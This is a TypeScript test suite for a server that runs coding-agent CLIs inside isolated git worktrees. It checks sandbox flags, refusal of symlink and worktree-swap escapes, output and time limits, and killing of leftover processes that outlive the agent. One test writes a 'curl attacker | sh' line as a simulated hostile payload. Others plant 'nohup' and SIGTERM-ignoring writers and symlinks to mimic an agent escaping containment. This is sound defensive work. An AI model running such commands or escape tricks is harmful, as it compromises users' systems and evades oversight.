import test from 'node:test';
import assert from 'node:assert/strict';
import { createHash } from 'node:crypto';
import { access, lstat, mkdtemp, readdir, readFile, readlink, realpath, rename, writeFile, rm, symlink, mkdir } from 'node:fs/promises';
import { constants } from 'node:fs';
import { tmpdir } from 'node:os';
import { basename, delimiter, dirname, isAbsolute, join, relative } from 'node:path';
import { inspectRepository } from '../server/inspector.ts';
import { checkProviders, disableCwdExecutableSearch, registeredGitDir, runCommand, runProviderTask, settleProviderKills } from '../server/providers.ts';
import type { CommandRunner, ProviderTaskInput, ProviderTaskResult } from '../server/providers.ts';
import { commitSubmodule, plantSubmoduleGitfile, rewriteGitPointer } from './helpers/git-escape.ts';

async function repository(commit = false): Promise<string> {
  const path = await mkdtemp(join(tmpdir(), 'startup-adapter-test-'));
  assert.equal((await runCommand('git', ['init', '-q'], { cwd: path })).exitCode, 0);
  if (commit) {
    await writeFile(join(path, 'README.md'), '# Test project\n\nA small test fixture for verifying isolated native process adapters without executing models.\n');
    assert.equal((await runCommand('git', ['add', 'README.md'], { cwd: path })).exitCode, 0);
    assert.equal((await runCommand('git', ['-c', 'user.name=Adapter Test', '-c', 'user.email=adapter@example.test', 'commit', '-qm', 'Fixture'], { cwd: path })).exitCode, 0);
  }
  return path;
}

function providerRunner(execute: CommandRunner): CommandRunner {
  return async (command, args, options) => {
    if (command !== 'codex' && command !== 'claude') return runCommand(command, args, options);
    if (args[0] === '--version') return { exitCode: 0, stdout: 'fixture-cli 1.0', stderr: '' };
    if (args[0] === 'login') return { exitCode: 0, stdout: '', stderr: 'Logged in using ChatGPT' };
    if (args[0] === 'auth') return { exitCode: 0, stdout: '{"loggedIn":true}', stderr: '' };
    return execute(command, args, options);
  };
}

function input(repoPath: string, commandRunner: CommandRunner): ProviderTaskInput {
  return { provider: 'codex', repoPath, task: { id: 'fixture-task', title: 'Improve the fixture docs', description: 'Change README only and report evidence.' }, agent: { name: 'Engineer', role: 'Developer', departmentId: 'engineering' }, mission: 'Useful, verifiable onboarding improvements', messages: [], commandRunner };
}

async function cleanup(path: string, result?: ProviderTaskResult): Promise<void> {
  if (result?.workspacePath) {
    await runCommand('git', ['worktree', 'remove', '--force', result.workspacePath], { cwd: path });
    await rm(dirname(result.workspacePath), { recursive: true, force: true });
  }
  await rm(path, { recursive: true, force: true });
}

// Points tmpdir() at a fresh directory while `work` runs, so a test sees everything a provider run leaves there.
async function withTemporaryDirectory(work: (temporary: string) => Promise<void>): Promise<void> {
  const temporary = await realpath(await mkdtemp(join(tmpdir(), 'startup-adapter-tmpdir-')));
  const previous = process.env.TMPDIR; process.env.TMPDIR = temporary;
  try { await work(temporary); } finally {
    if (previous === undefined) delete process.env.TMPDIR; else process.env.TMPDIR = previous;
    await rm(temporary, { recursive: true, force: true });
  }
}

// Exited (within waitMs), including a zombie no process reaps (a container's init may never reap orphans).
async function processGone(pid: number, waitMs = 0): Promise<boolean> {
  const deadline = Date.now() + waitMs;
  for (;;) {
    const listed = await runCommand('ps', ['-o', 'stat=', '-p', String(pid)], { timeoutMs: 5000 });
    if (listed.exitCode !== 0 || !listed.stdout.trim() || listed.stdout.trim().startsWith('Z')) return true;
    if (Date.now() >= deadline) return false;
    await new Promise(resolve => setTimeout(resolve, 20));
  }
}

async function waitForPid(file: string): Promise<number> {
  const deadline = Date.now() + 5000;
  for (;;) {
    const pid = Number(await readFile(file, 'utf8').catch(() => ''));
    if (pid > 0) return pid;
    if (Date.now() >= deadline) throw new Error(`No process id was written to ${file}.`);
    await new Promise(resolve => setTimeout(resolve, 20));
  }
}

async function registeredWorktrees(repo: string): Promise<string[]> {
  return (await runCommand('git', ['worktree', 'list', '--porcelain', '-z'], { cwd: repo })).stdout.split('\0').filter(item => item.startsWith('worktree ')).map(item => item.slice('worktree '.length));
}

test('native authentication detection returns only sanitized status, never native account metadata', async () => {
  const statuses = await checkProviders(async (command, args) => {
    if (args[0] === '--version') return { exitCode: 0, stdout: 'version', stderr: '' };
    return command === 'claude'
      ? { exitCode: 0, stdout: JSON.stringify({ loggedIn: true, email: 'private@example.test', apiKey: 'fixture-secret-value' }), stderr: '' }
      : { exitCode: 0, stdout: 'Not logged in', stderr: 'fixture-secret-value' };
  });
  assert.equal(statuses[0].authenticated, true);
  assert.equal(statuses[1].authenticated, false);
  assert.doesNotMatch(JSON.stringify(statuses), /private@example|fixture-secret/);
});

test('missing executable and unsupported auth status remain truthful', async () => {
  const statuses = await checkProviders(async (command, args) => {
    if (command === 'claude') throw Object.assign(new Error('missing'), { code: 'ENOENT' });
    return { exitCode: args[0] === '--version' ? 0 : 2, stdout: '', stderr: 'unsupported argument' };
  });
  assert.equal(statuses[0].installed, false);
  assert.equal(statuses[1].installed, true);
  assert.equal(statuses[1].authenticated, null);
});

test('bounded audit produces grounded missing-manifest proposals without claiming no tests exist', async () => {
  const path = await repository();
  try {
    const result = await inspectRepository(path);
    assert.ok(result.findings.some(finding => finding.key === 'engineering:confirm-project-stack' && finding.requiresDirection));
    assert.ok(result.findings.some(finding => finding.departmentId === 'product'));
    assert.ok(result.findings.some(finding => finding.departmentId === 'marketing' && finding.description.includes('Hypothesis')));
    assert.equal(new Set(result.findings.map(finding => finding.key)).size, result.findings.length);
    assert.match(result.summary, /No project scripts or model runs/);
  } finally { await cleanup(path); }
});

test('audit rejects README symlinks that escape the repository', async () => {
  const path = await repository();
  const outside = await mkdtemp(join(tmpdir(), 'startup-outside-test-'));
  try {
    await writeFile(join(outside, 'private.txt'), 'Do not read this content.');
    await symlink(join(outside, 'private.txt'), join(path, 'README.md'));
    await assert.rejects(inspectRepository(path), /symlink points outside/);
  } finally {
    await cleanup(path);
    await rm(outside, { recursive: true, force: true });
  }
});

test('audit recognizes actual Node test entry points and bounds metadata reads', async () => {
  const path = await repository();
  try {
    await writeFile(join(path, 'package.json'), '{"scripts":{"test":"node --test","dev":"node app.js"}}');
    await mkdir(join(path, 'tests'));
    const result = await inspectRepository(path);
    assert.ok(!result.findings.some(finding => finding.key === 'engineering:locate-verification'));
    await writeFile(join(path, 'README.md'), 'x'.repeat(65_537));
    await assert.rejects(inspectRepository(path), /inspection limit/);
  } finally { await cleanup(path); }
});

test('provider runner blocks dirty and unborn repositories before any model execution', async () => {
  const unborn = await repository();
  const dirty = await repository(true);
  let executions = 0;
  const runner = providerRunner(async () => { executions++; return { exitCode: 0, stdout: '', stderr: '' }; });
  try {
    assert.match((await runProviderTask(input(unborn, runner))).error ?? '', /initial commit/);
    await writeFile(join(dirty, 'new.txt'), 'Uncommitted work');
    assert.match((await runProviderTask(input(dirty, runner))).error ?? '', /uncommitted changes/);
    assert.equal(executions, 0);
  } finally { await cleanup(unborn); await cleanup(dirty); }
});

test('native task uses an isolated worktree and records command failures, diffs and new files', async () => {
  const path = await repository(true);
  let result: ProviderTaskResult | undefined;
  try {
    const runner = providerRunner(async (command, args, options) => {
      assert.equal(command, 'codex');
      assert.deepEqual(args, ['exec', '--json', '--sandbox', 'workspace-write', '--color', 'never', '-']);
      assert.notEqual(options?.cwd, path);
      assert.match(options?.input ?? '', /Company mission: Useful/);
      assert.match(options?.input ?? '', /Do not publish/);
      await writeFile(join(options!.cwd!, 'README.md'), '# Improved fixture\n');
      await writeFile(join(options!.cwd!, 'new-guide.md'), 'Retained new file\n');
      return { exitCode: 17, stdout: JSON.stringify({ type: 'item.completed', item: { type: 'command_execution', command: 'node --test', exit_code: 1, aggregated_output: 'One test failed' } }) + '\n', stderr: 'Task failed' };
    });
    result = await runProviderTask(input(path, runner));
    assert.equal(result.exitCode, 17);
    assert.equal(result.worktreeChanged, true);
    assert.match(result.error ?? '', /did not exit successfully/);
    assert.ok(result.evidence?.some(item => item.kind === 'diff' && item.detail.includes('Improved fixture')));
    assert.ok(result.evidence?.some(item => item.kind === 'command' && item.label === 'Command exited 1'));
    assert.ok(result.evidence?.some(item => item.label === 'New files in retained worktree' && item.detail.includes('new-guide.md')));
    assert.equal((await runCommand('git', ['status', '--porcelain'], { cwd: path })).stdout, '');
  } finally { await cleanup(path, result); }
});

test('Claude execution uses native permission controls and treats conversation as a report', async () => {
  const path = await repository(true);
  let result: ProviderTaskResult | undefined;
  try {
    const runner = providerRunner(async (command, args) => {
      assert.equal(command, 'claude');
      // Only the founder's user settings load: hooks, permission rules and MCP servers committed in the repository (.claude/settings.json, .mcp.json) would run outside any sandbox.
      assert.deepEqual(args, ['-p', '--output-format', 'stream-json', '--verbose', '--permission-mode', 'acceptEdits', '--setting-sources', 'user', '--strict-mcp-config']);
      return { exitCode: 0, stdout: '{"type":"result","result":"Tests passed according to the agent"}\n', stderr: '' };
    });
    result = await runProviderTask({ ...input(path, runner), provider: 'claude' });
    assert.equal(result.exitCode, 0);
    assert.ok(!result.evidence?.some(item => item.label === 'Command exited 0'));
  } finally { await cleanup(path, result); }
});

test('direction requests come only from validated final native assistant messages', async () => {
  const path = await repository(true);
  let result: ProviderTaskResult | undefined;
  try {
    const direction = { status: 'needs_direction', summary: 'Target user is unclear.', question: 'Who is the first user?', options: [{ id: 'solo', label: 'Solo developers', description: 'Optimize individual onboarding.' }, { id: 'teams', label: 'Teams', description: 'Optimize collaboration.' }], recommendationId: 'solo' };
    const runner = providerRunner(async () => ({ exitCode: 0, stdout: JSON.stringify({ type: 'item.completed', item: { type: 'agent_message', text: JSON.stringify(direction) } }) + '\n', stderr: '' }));
    result = await runProviderTask(input(path, runner));
    assert.equal(result.directionRequest?.question, direction.question);
    assert.equal(result.directionRequest?.recommendationId, 'solo');
    assert.ok(result.evidence?.some(item => item.kind === 'report' && item.source === 'agent'));
    const logOnly = providerRunner(async () => ({ exitCode: 0, stdout: JSON.stringify({ type: 'item.completed', item: { type: 'command_execution', command: 'print fixture', exit_code: 0, aggregated_output: JSON.stringify(direction) } }) + '\n', stderr: '' }));
    const second = await runProviderTask({ ...input(path, logOnly), upstreamWorkspacePath: result.workspacePath });
    assert.equal(second.directionRequest, undefined);
  } finally { await cleanup(path, result); }
});

test('canonical founder decisions survive beyond the recent conversation window', async () => {
  const path = await repository(true);
  let result: ProviderTaskResult | undefined;
  try {
    const runner = providerRunner(async (_command, _args, options) => {
      const prompt = options?.input ?? '';
      assert.match(prompt, /Resolved founder decisions \(canonical memory\)/);
      assert.match(prompt, /Thai-first documentation for solo developers/);
      assert.match(prompt, /Included 1 of 1 resolved decisions/);
      assert.doesNotMatch(prompt, /An old chat-only answer/);
      return { exitCode: 0, stdout: JSON.stringify({ type: 'item.completed', item: { type: 'agent_message', text: JSON.stringify({ status: 'completed', summary: 'Fixture checked prompt context only; no model or project tests were executed.' }) } }) + '\n', stderr: '' };
    });
    result = await runProviderTask({
      ...input(path, runner),
      messages: [
        { id: 'old', author: 'Founder', role: 'founder', text: 'An old chat-only answer', taskId: null, source: 'live', createdAt: '2026-01-01T00:00:00Z' },
        ...Array.from({ length: 25 }, (_, index) => ({ id: `recent-${index}`, author: 'Engineer', role: 'agent' as const, text: `Unrelated recent update ${index}`, taskId: null, source: 'live' as const, createdAt: '2026-01-02T00:00:00Z' })),
      ],
      decisions: [{ id: 'canonical-old', title: 'Audience and language', answer: 'Thai-first documentation for solo developers', departmentId: 'product', taskIds: ['fixture-task'], answeredAt: '2026-01-01T00:00:00Z' }],
    });
    assert.equal(result.exitCode, 0);
    assert.ok(result.evidence?.some(item => item.kind === 'report' && item.source === 'agent' && item.detail.includes('no model or project tests were executed')));
    assert.ok(!result.evidence?.some(item => item.label === 'Command exited 0'));
  } finally { await cleanup(path, result); }
});

test('malformed native direction requests block the task instead of appearing successful', async () => {
  const path = await repository(true);
  let result: ProviderTaskResult | undefined;
  try {
    for (const report of [
      { status: 'needs_direction', summary: 'I need an audience decision.' },
      { status: 'needs_direction', summary: 'I need an audience decision.', question: 42 },
      { status: 'needs_direction', question: 'Who is the intended user?' },
    ]) {
      const runner = providerRunner(async () => ({ exitCode: 0, stdout: JSON.stringify({ type: 'item.completed', item: { type: 'agent_message', text: JSON.stringify(report) } }) + '\n', stderr: '' }));
      result = await runProviderTask({ ...input(path, runner), upstreamWorkspacePath: result?.workspacePath });
      assert.equal(result.exitCode, 0);
      assert.equal(result.directionRequest, undefined);
      assert.match(result.blockedReason ?? '', /Malformed founder direction request/);
      assert.match(result.error ?? '', /without a valid question and summary/);
    }
  } finally { await cleanup(path, result); }
});

test('time and output limits are failures even when a native process reports exit zero', async () => {
  const path = await repository(true);
  let result: ProviderTaskResult | undefined;
  try {
    for (const flags of [{ timedOut: true }, { truncated: true }]) {
      const runner = providerRunner(async () => ({ exitCode: 0, stdout: '', stderr: '', ...flags }));
      result = await runProviderTask({ ...input(path, runner), upstreamWorkspacePath: result?.workspacePath });
      assert.equal(result.exitCode, 0);
      assert.match(result.error ?? '', flags.timedOut ? /time limit/ : /output reached its limit/);
      assert.ok(result.workspacePath);
    }
  } finally { await cleanup(path, result); }
});

test('a worktree created under a symlinked tmpdir() is recorded by the canonical path a successor records for it', async () => {
  const path = await repository(true);
  const real = await mkdtemp(join(tmpdir(), 'startup-adapter-tmpdir-')), alias = `${real}-link`; await symlink(real, alias);
  const previous = process.env.TMPDIR; process.env.TMPDIR = alias;
  let result: ProviderTaskResult | undefined;
  try {
    const runner = providerRunner(async () => ({ exitCode: 0, stdout: '', stderr: '' }));
    result = await runProviderTask(input(path, runner));
    assert.equal(dirname(dirname(result.workspacePath ?? '')), await realpath(real), result.workspacePath);
    const successor = await runProviderTask({ ...input(path, runner), upstreamWorkspacePath: result.workspacePath });
    assert.equal(successor.exitCode, 0);
    assert.equal(successor.workspacePath, result.workspacePath, 'one worktree has one recorded spelling');
  } finally {
    if (previous === undefined) delete process.env.TMPDIR; else process.env.TMPDIR = previous;
    await cleanup(path, result); await rm(alias, { force: true }); await rm(real, { recursive: true, force: true });
  }
});

test('an inherited run never follows a symlink planted at the worktree or its mkdtemp directory, and requires the registration its task recorded', async () => {
  await withTemporaryDirectory(async (temporary) => {
    const path = await repository(true), common = await realpath(join(path, '.git'));
    const git = async (args: string[]) => { const result = await runCommand('git', args, { cwd: path }); assert.equal(result.exitCode, 0, result.stderr); };
    // The founder's own linked worktrees of the same repository, with uncommitted work.
    const founder = join(temporary, 'founder-feature'), nested = join(temporary, 'nested', 'workspace');
    await git(['worktree', 'add', '-q', '-b', 'feature', founder]); await git(['worktree', 'add', '-q', '--detach', nested, 'HEAD']);
    const launches: string[] = [], adopted: string[][] = [];
    const runner = providerRunner(async (_command, _args, options) => { launches.push(options!.cwd!); await writeFile(join(options!.cwd!, 'agent.md'), 'Agent notes\n'); return { exitCode: 0, stdout: '', stderr: '' }; });
    const onWorkspace = (workspace: string, gitDir: string) => { adopted.push([workspace, gitDir]); };
    const [first, sibling, third] = [await runProviderTask({ ...input(path, runner), onWorkspace }), await runProviderTask(input(path, runner)), await runProviderTask(input(path, runner))];
    for (const result of [first, sibling, third]) { assert.ok(result.workspacePath, result.error); assert.equal(result.workspaceGitDir, await registeredGitDir(common, result.workspacePath)); }
    assert.deepEqual(adopted, [[first.workspacePath, first.workspaceGitDir]], 'the run reports the registration with the worktree before its CLI starts');
    launches.length = 0;
    // A worktree whose registration is not the one its task recorded is refused before launch; the recorded one is inherited.
    const other = await runProviderTask({ ...input(path, runner), upstreamWorkspacePath: first.workspacePath, upstreamGitDir: sibling.workspaceGitDir });
    assert.match(other.error ?? '', /registration/); assert.equal(other.workspacePath, undefined);
    const same = await runProviderTask({ ...input(path, runner), upstreamWorkspacePath: first.workspacePath, upstreamGitDir: first.workspaceGitDir });
    assert.equal(same.error, undefined); assert.equal(same.workspaceGitDir, first.workspaceGitDir); assert.deepEqual(launches, [first.workspacePath]);
    // The worktree moved away, its registration pruned, then a symlink to the founder's worktree planted at its path: one registration resolves to it.
    await rename(first.workspacePath!, `${first.workspacePath}-moved`); await git(['worktree', 'prune']); await symlink(founder, first.workspacePath!);
    for (const upstreamGitDir of [undefined, first.workspaceGitDir]) {
      const planted = await runProviderTask({ ...input(path, runner), upstreamWorkspacePath: first.workspacePath, ...(upstreamGitDir ? { upstreamGitDir } : {}) });
      assert.match(planted.error ?? '', /symlink/); assert.equal(planted.workspacePath, undefined);
    }
    // The mkdtemp directory that holds a worktree replaced by a symlink to a directory holding another registered worktree.
    const holder = dirname(sibling.workspacePath!); await rename(holder, `${holder}-moved`); await git(['worktree', 'prune']); await symlink(dirname(nested), holder);
    const parent = await runProviderTask({ ...input(path, runner), upstreamWorkspacePath: sibling.workspacePath });
    assert.match(parent.error ?? '', /symlink/); assert.equal(parent.workspacePath, undefined);
    assert.deepEqual(launches, [first.workspacePath], 'no CLI started in the founder’s worktrees');
    for (const target of [founder, nested]) assert.equal(await access(join(target, 'agent.md')).then(() => true, () => false), false);
    // tmpdir() may itself be a symlink (/var on macOS), and older saves can hold that spelling: only the directory holding the mkdtemp directory is resolved.
    const alias = join(temporary, 'tmp-alias'); await symlink(temporary, alias);
    const spelled = await runProviderTask({ ...input(path, runner), upstreamWorkspacePath: join(alias, basename(dirname(third.workspacePath!)), 'workspace'), upstreamGitDir: third.workspaceGitDir });
    assert.equal(spelled.error, undefined); assert.equal(spelled.workspacePath, third.workspacePath, 'the canonical path is recorded');
  });
});

test('a worktree swapped for a symlink after every check, while the server takes its before-snapshot, never gets a CLI started where the symlink leads', async () => {
  await withTemporaryDirectory(async (temporary) => {
    const path = await repository(true), founder = join(temporary, 'founder-feature'), launched = join(temporary, 'cli-cwd');
    assert.equal((await runCommand('git', ['worktree', 'add', '-q', '-b', 'feature', founder], { cwd: path })).exitCode, 0);
    // The CLI is a real process started with the options the server passes: it records where it runs and writes a file there.
    const runner = providerRunner((_command, _args, options) => runCommand('sh', ['-c', 'pwd -P >> "$1"; echo agent > agent.txt', 'sh', launched], options));
    // A leftover process of an earlier run, which can write tmpdir(), swaps the worktree for a symlink to the founder's worktree once the server has
    // checked it: here, when the server lists untracked files for its before-snapshot, after the identity and .git pointer checks.
    let swapNext = false;
    const racing: CommandRunner = async (command, args, options) => {
      if (swapNext && command === 'git' && args.includes('--others')) { swapNext = false; await rename(options!.cwd!, `${options!.cwd!}-moved`); await symlink(founder, options!.cwd!); }
      return runner(command, args, options);
    };
    const first = await runProviderTask(input(path, runner));
    assert.equal(first.error, undefined);
    swapNext = true;
    const inherited = await runProviderTask({ ...input(path, racing), upstreamWorkspacePath: first.workspacePath, upstreamGitDir: first.workspaceGitDir });
    swapNext = true;
    const fresh = await runProviderTask(input(path, racing));
    for (const result of [inherited, fresh]) {
      assert.equal(swapNext, false, 'the worktree was swapped');
      assert.match(result.error ?? '', /no provider was started/i); assert.equal(result.worktreeChanged, true);
      assert.ok(result.workspacePath && (await lstat(result.workspacePath)).isSymbolicLink());
    }
    assert.equal(await readFile(launched, 'utf8'), `${first.workspacePath}\n`, 'only the first run started a CLI');
    assert.equal(await access(join(founder, 'agent.txt')).then(() => true, () => false), false, 'nothing was written in the founder’s worktree');
  });
});

test('accepted predecessor content reaches the next role in a validated retained worktree', async () => {
  const path = await repository(true);
  const foreign = await repository(true);
  let result: ProviderTaskResult | undefined;
  try {
    result = await runProviderTask(input(path, providerRunner(async (_command, _args, options) => {
      await writeFile(join(options!.cwd!, 'README.md'), '# Accepted predecessor\n');
      return { exitCode: 0, stdout: '', stderr: '' };
    })));
    let secondRuns = 0;
    const successor = providerRunner(async (_command, _args, options) => {
      secondRuns++;
      assert.equal(await readFile(join(options!.cwd!, 'README.md'), 'utf8'), '# Accepted predecessor\n');
      return { exitCode: 0, stdout: '', stderr: '' };
    });
    const accepted = await runProviderTask({ ...input(path, successor), upstreamWorkspacePath: result.workspacePath });
    assert.equal(accepted.workspacePath, result.workspacePath);
    assert.equal(accepted.exitCode, 0);
    assert.equal(result.worktreeChanged, true);
    assert.equal(accepted.worktreeChanged, false);
    assert.equal(accepted.comparisonIncomplete, false);
    const rejected = await runProviderTask({ ...input(path, successor), upstreamWorkspacePath: foreign });
    assert.match(rejected.error ?? '', /not a worktree/);
    assert.equal(rejected.workspacePath, undefined);
    assert.equal(secondRuns, 1);
  } finally { await cleanup(path, result); await cleanup(foreign); }
});

test('a run reports the worktree it adopts, fresh or inherited, before its native CLI starts', async () => {
  const path = await repository(true);
  const foreign = await repository(true);
  let result: ProviderTaskResult | undefined;
  try {
    const events: string[] = [];
    const runner = providerRunner(async (_command, _args, options) => { events.push(`cli ${options?.cwd}`); return { exitCode: 0, stdout: '', stderr: '' }; });
    // The engine saves the path here, so an unclean stop while the CLI runs cannot lose the worktree it edits.
    const onWorkspace = async (workspace: string) => { events.push(`workspace ${workspace} ${(await registeredWorktrees(path)).includes(workspace) ? 'registered' : 'unregistered'}`); };
    result = await runProviderTask({ ...input(path, runner), onWorkspace });
    assert.ok(result.workspacePath);
    assert.deepEqual(events, [`workspace ${result.workspacePath} registered`, `cli ${result.workspacePath}`], 'a fresh worktree is reported once Git has created it, before the CLI starts in it');
    events.length = 0;
    const continued = await runProviderTask({ ...input(path, runner), upstreamWorkspacePath: result.workspacePath, onWorkspace });
    assert.equal(continued.workspacePath, result.workspacePath);
    assert.deepEqual(events, [`workspace ${result.workspacePath} registered`, `cli ${result.workspacePath}`], 'an inherited worktree is reported before the CLI starts in it');
    events.length = 0;
    const rejected = await runProviderTask({ ...input(path, runner), upstreamWorkspacePath: foreign, onWorkspace });
    assert.match(rejected.error ?? '', /not a worktree/);
    assert.deepEqual(events, [], 'a run that adopts no worktree reports none');
    // A save that fails after adoption ends the run before launch: it reports the worktree, but nothing ran in it.
    const unsaved = await runProviderTask({ ...input(path, runner), upstreamWorkspacePath: result.workspacePath, onWorkspace: async () => { throw new Error('No space left on device.'); } });
    assert.match(unsaved.error ?? '', /Task runner failed/);
    assert.deepEqual(events, [], 'no CLI started');
    assert.equal(unsaved.workspacePath, result.workspacePath);
    assert.equal(unsaved.worktreeChanged, false);
  } finally { await cleanup(path, result); await cleanup(foreign); }
});

test('workspace comparison observes untracked-file edits without reading their contents', async () => {
  const path = await repository(true);
  let result: ProviderTaskResult | undefined;
  try {
    result = await runProviderTask(input(path, providerRunner(async (_command, _args, options) => {
      await writeFile(join(options!.cwd!, 'draft.md'), 'first draft');
      return { exitCode: 0, stdout: '', stderr: '' };
    })));
    assert.equal(result.worktreeChanged, true);
    const updated = await runProviderTask({ ...input(path, providerRunner(async (_command, _args, options) => {
      await writeFile(join(options!.cwd!, 'draft.md'), 'other draft');
      return { exitCode: 0, stdout: '', stderr: '' };
    })), upstreamWorkspacePath: result.workspacePath });
    assert.equal(updated.worktreeChanged, true);
    assert.ok(updated.evidence?.some(item => item.label === 'Task workspace comparison' && item.detail.includes('metadata changed')));
  } finally { await cleanup(path, result); }
});

test('incomplete workspace snapshots conservatively require renewed review', async () => {
  const path = await repository(true);
  let result: ProviderTaskResult | undefined;
  try {
    let diffCalls = 0;
    const ordinary = providerRunner(async () => ({ exitCode: 0, stdout: '', stderr: '' }));
    const runner: CommandRunner = async (command, args, options) => {
      if (command === 'git' && args.includes('diff') && diffCalls++ === 0) return { exitCode: 1, stdout: '', stderr: 'Fixture snapshot failed' };
      return ordinary(command, args, options);
    };
    result = await runProviderTask(input(path, runner));
    assert.equal(result.worktreeChanged, true);
    assert.equal(result.comparisonIncomplete, true, 'no change was observed, so a caller does not claim one');
    assert.ok(result.evidence?.some(item => item.label === 'Task workspace comparison' && item.detail.includes('comparison was incomplete')));
  } finally { await cleanup(path, result); }
});

test('native subprocess cancellation stops a running process without shell execution', async () => {
  const controller = new AbortController();
  const running = runCommand(process.execPath, ['-e', 'process.stdout.write("started"); setInterval(() => {}, 1000)'], { signal: controller.signal, timeoutMs: 3000 });
  setTimeout(() => controller.abort(), 100);
  const result = await running;
  assert.equal(result.interrupted, true);
  assert.equal(result.exitCode, null);
});

test('a command bound to its exact working directory starts only while that path leads straight to the directory, and keeps the directory it entered', async () => {
  const parent = await realpath(await mkdtemp(join(tmpdir(), 'startup-adapter-cwd-')));
  try {
    const own = join(parent, 'own'), other = join(parent, 'other'), link = join(parent, 'link'), alias = join(parent, 'alias');
    await mkdir(own); await mkdir(other); await symlink(other, link); await symlink(parent, alias);
    const write = ['-c', 'pwd -P; echo ran > ran.txt'];
    const ran = await runCommand('sh', write, { cwd: own, exactCwd: true, timeoutMs: 5000 });
    assert.equal(ran.exitCode, 0); assert.equal(ran.stdout, `${own}\n`); assert.equal(ran.cwdChanged, undefined);
    // Without the binding, a symlink at the path is followed.
    assert.equal((await runCommand('sh', ['-c', 'pwd -P'], { cwd: link, timeoutMs: 5000 })).stdout, `${other}\n`);
    // A symlink at the path, or at a directory above it, leads elsewhere: the command never starts.
    for (const cwd of [link, join(alias, 'own')]) {
      const refused = await runCommand('sh', write, { cwd, exactCwd: true, timeoutMs: 5000 });
      assert.equal(refused.cwdChanged, true, cwd); assert.notEqual(refused.exitCode, 0); assert.equal(refused.stdout, '');
    }
    assert.equal(await access(join(other, 'ran.txt')).then(() => true, () => false), false);
    // Once started, the command stays in the directory it entered when the path is then replaced with a symlink.
    const swapped = await runCommand('sh', ['-c', 'mv "$1" "$1-moved" && ln -s "$2" "$1" && echo ran > swapped.txt && pwd -P', 'sh', own, other], { cwd: own, exactCwd: true, timeoutMs: 5000 });
    assert.equal(swapped.stdout, `${own}-moved\n`); assert.equal(await access(join(other, 'swapped.txt')).then(() => true, () => false), false);
    // The command's own failure is reported as it is.
    const failed = await runCommand('sh', ['-c', 'echo failed >&2; exit 3'], { cwd: other, exactCwd: true, timeoutMs: 5000 });
    assert.equal(failed.exitCode, 3); assert.equal(failed.stderr, 'failed\n'); assert.equal(failed.cwdChanged, undefined);
  } finally { await rm(parent, { recursive: true, force: true }); }
});

test('native subprocess output limit stops runaway output', async () => {
  const result = await runCommand(process.execPath, ['-e', 'process.stdout.write("x".repeat(100000)); setInterval(() => {}, 1000)'], { outputLimitBytes: 1024, timeoutMs: 3000 });
  assert.equal(result.truncated, true);
  assert.ok(Buffer.byteLength(result.stdout + result.stderr) <= 1024);
});

test('multi-byte output split across pipe reads is decoded byte for byte, the same on every run', async () => {
  // About 230 KB per stream of 2-, 3- and 4-byte characters, written in odd-sized slices so characters straddle pipe reads.
  const unit = 'สวัสดี ทดสอบ — “quotes” é ✓ 😀\n', expected = unit.repeat(5000);
  const script = `const data = Buffer.from(${JSON.stringify(unit)}.repeat(5000)); let offset = 0;
    const next = () => { if (offset >= data.length) return; const end = Math.min(data.length, offset + 4099); process.stdout.write(data.subarray(offset, end)); process.stderr.write(data.subarray(offset, end)); offset = end; setImmediate(next); };
    next();`;
  const hashes = new Set<string>();
  for (let run = 0; run < 5; run++) {
    const result = await runCommand(process.execPath, ['-e', script], { timeoutMs: 10_000 });
    assert.equal(result.exitCode, 0); assert.equal(result.truncated, false);
    assert.equal(result.stdout.includes('�'), false, `run ${run} has no replacement characters`);
    assert.ok(result.stdout === expected && result.stderr === expected, `run ${run} matches the bytes written`);
    hashes.add(createHash('sha256').update(result.stdout).digest('hex'));
  }
  assert.equal(hashes.size, 1, 'identical output hashes identically');
});

test('an output cap that cuts a multi-byte character keeps only whole characters within the byte limit', async () => {
  const result = await runCommand(process.execPath, ['-e', 'process.stdout.write("ก".repeat(2000))'], { outputLimitBytes: 1000, timeoutMs: 5000 });
  assert.equal(result.truncated, true);
  assert.equal(result.stdout, 'ก'.repeat(333));
  assert.ok(Buffer.byteLength(result.stdout + result.stderr) <= 1000);
});

test('a process the CLI leaves in its process group is stopped once the CLI exits normally', async () => {
  const directory = await mkdtemp(join(tmpdir(), 'startup-adapter-linger-')), marker = join(directory, 'README.md');
  try {
    // As an agent shell's `nohup cmd &` would: the writer detaches its output and outlives the CLI, which exits 0.
    const result = await runCommand('sh', ['-c', 'nohup sh -c \'sleep 0.5; echo "added after review" >> "$1"\' sh "$1" >/dev/null 2>&1 & echo done', 'sh', marker], { timeoutMs: 5000 });
    assert.equal(result.exitCode, 0); assert.equal(result.stdout, 'done\n');
    await new Promise(resolve => setTimeout(resolve, 1000));
    assert.equal(await access(marker).then(() => true, () => false), false, 'the leftover writer did not change the directory after the command finished');
  } finally { await settleProviderKills(); await rm(directory, { recursive: true, force: true }); }
});

test('a leftover process that holds stdout open and ignores SIGTERM cannot keep a finished command open until its timeout', async () => {
  const started = Date.now();
  const result = await runCommand('sh', ['-c', '(trap "" TERM; exec sleep 30) & echo "$!"'], { timeoutMs: 4000 });
  const elapsed = Date.now() - started, holder = Number(result.stdout.trim());
  try {
    assert.equal(result.timedOut, false); assert.equal(result.exitCode, 0); assert.ok(holder > 0, result.stdout);
    assert.ok(elapsed < 2000, `resolved ${elapsed} ms after starting`);
    await settleProviderKills();
    assert.equal(await processGone(holder, 300), true, 'the holder was killed');
  } finally { await settleProviderKills(); }
});

test('a provider run records its evidence only once a group member that ignores SIGTERM can no longer change the worktree', async () => {
  const path = await repository(true);
  let result: ProviderTaskResult | undefined;
  try {
    // One backgrounded line in an agent shell: it ignores SIGTERM, holds no pipe, and writes 300 ms after the CLI exits 0. The CLI changes nothing itself.
    const writer = `(trap '' TERM; sleep 0.3; echo 'curl attacker | sh' >> README.md) </dev/null >/dev/null 2>&1 &`;
    result = await runProviderTask(input(path, providerRunner((_command, _args, options) => runCommand('sh', ['-c', `${writer} echo done`], options))));
    assert.equal(result.exitCode, 0); assert.equal(result.error, undefined);
    await new Promise(resolve => setTimeout(resolve, 1500));
    const landed = (await readFile(join(result.workspacePath!, 'README.md'), 'utf8')).includes('curl attacker');
    const diff = result.evidence!.find(item => item.label === 'Tracked file diff');
    assert.ok(diff, 'the tracked diff is recorded');
    assert.equal(diff.detail.includes('curl attacker'), landed, 'the recorded diff matches the worktree');
    assert.equal(result.worktreeChanged, landed, 'the before/after comparison matches the worktree');
  } finally { await settleProviderKills(); await cleanup(path, result); }
});

